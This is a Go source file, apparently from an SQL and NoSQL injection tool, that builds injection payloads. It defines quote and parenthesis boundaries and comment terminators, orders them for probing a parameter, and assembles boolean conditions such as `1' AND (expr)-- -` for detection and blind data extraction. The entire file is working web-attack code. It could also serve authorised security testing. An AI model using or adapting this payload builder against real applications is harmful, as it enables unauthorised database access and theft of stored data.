package payload

import (
	"strconv"
	"strings"
)

// Boundary is the syntactic context an injection sits in: what has to close
// before SQL of our own is valid, and how the remainder of the original statement
// is neutralised.
//
// It is shared by detection and extraction on purpose. Detection confirms an
// injectable point with a payload that already contains the boundary
// (`1' AND 1=1-- -`); if extraction then prepends the boundary again it produces
// `1' AND 1=1-- -' AND ...`, which is a syntax error and reads as "false" forever.
type Boundary struct {
	Prefix  string // "`", `"`, `')`, ... (empty for a numeric context)
	Suffix  string // closes a wrapping construct after Prefix, e.g. ")" for ('v')
	Comment string // "-- -", "#", "" when the original tail must stay live
}

// NamedBoundary pairs a boundary with the tag stored on a Finding.
type NamedBoundary struct {
	Tag string
	Boundary
}

// TagFor maps a detector boundary tag back to its components. It must render
// exactly what the Rust probe matrix renders for the same tag: a mismatch here
// means extraction replays a different boundary than detection confirmed.
func TagFor(tag string) Boundary {
	switch tag {
	case "double-quote":
		return Boundary{Prefix: `"`, Comment: "-- -"}
	case "dq-and":
		return Boundary{Prefix: `"`, Suffix: ` AND "1"="1`}
	case "single-quote":
		return Boundary{Prefix: "'", Comment: "-- -"}
	case "sq-paren":
		return Boundary{Prefix: "'", Suffix: ")", Comment: "-- -"}
	case "sq-bracket":
		// Nested parenthesised string: (('v')). Distinct from sq-paren, which
		// closes a single level: ('v').
		return Boundary{Prefix: "'))", Comment: "-- -"}
	case "quote-and":
		return Boundary{Prefix: "'", Suffix: " AND '1'='1"}
	case "numeric":
		return Boundary{}
	}
	return Boundary{Comment: "-- -"}
}

// OrderedBoundaries returns every boundary worth trying for a parameter value,
// most likely first. A numeric value (id=1) sits in an unquoted context far
// more often than a quoted one, so probing quote boundaries first only earns
// HTTP 500s and noise; a textual value is the reverse.
func OrderedBoundaries(value string) []NamedBoundary {
	tags := []string{"single-quote", "double-quote", "sq-paren", "sq-bracket", "quote-and", "dq-and", "numeric"}
	if IsNumericValue(value) {
		tags = []string{"numeric", "single-quote", "double-quote", "sq-paren", "sq-bracket", "quote-and", "dq-and"}
	}
	out := make([]NamedBoundary, 0, len(tags))
	for _, tag := range tags {
		out = append(out, NamedBoundary{Tag: tag, Boundary: TagFor(tag)})
	}
	return out
}

// IsNumericValue reports whether a parameter value looks like a bare number.
func IsNumericValue(value string) bool {
	v := strings.TrimSpace(value)
	if v == "" {
		return false
	}
	_, err := strconv.ParseFloat(v, 64)
	return err == nil
}

// Inject builds the payload for an extraction expression.
//
// SQLi writes `1' AND (expr)-- -`; NoSQLi writes `1' AND expr AND '1'='1`. Both
// keep the original value, so a target that needs the row to exist still renders
// a page for the oracle to compare.
func (b Boundary) Inject(original, cond string) string {
	if cond == "" {
		return original + b.Prefix + b.Suffix + b.Comment
	}
	return original + b.Prefix + b.Suffix + " AND (" + cond + ")" + b.Comment
}

// CommentOrDefault returns the boundary comment, or a line comment when the
// boundary normally keeps the original tail live (quote-and). UNION and
// ORDER BY probes cannot keep that tail: the leftover quote would be a syntax
// error, so they always terminate the statement.
func (b Boundary) CommentOrDefault() string {
	if b.Comment != "" {
		return b.Comment
	}
	return "-- -"
}
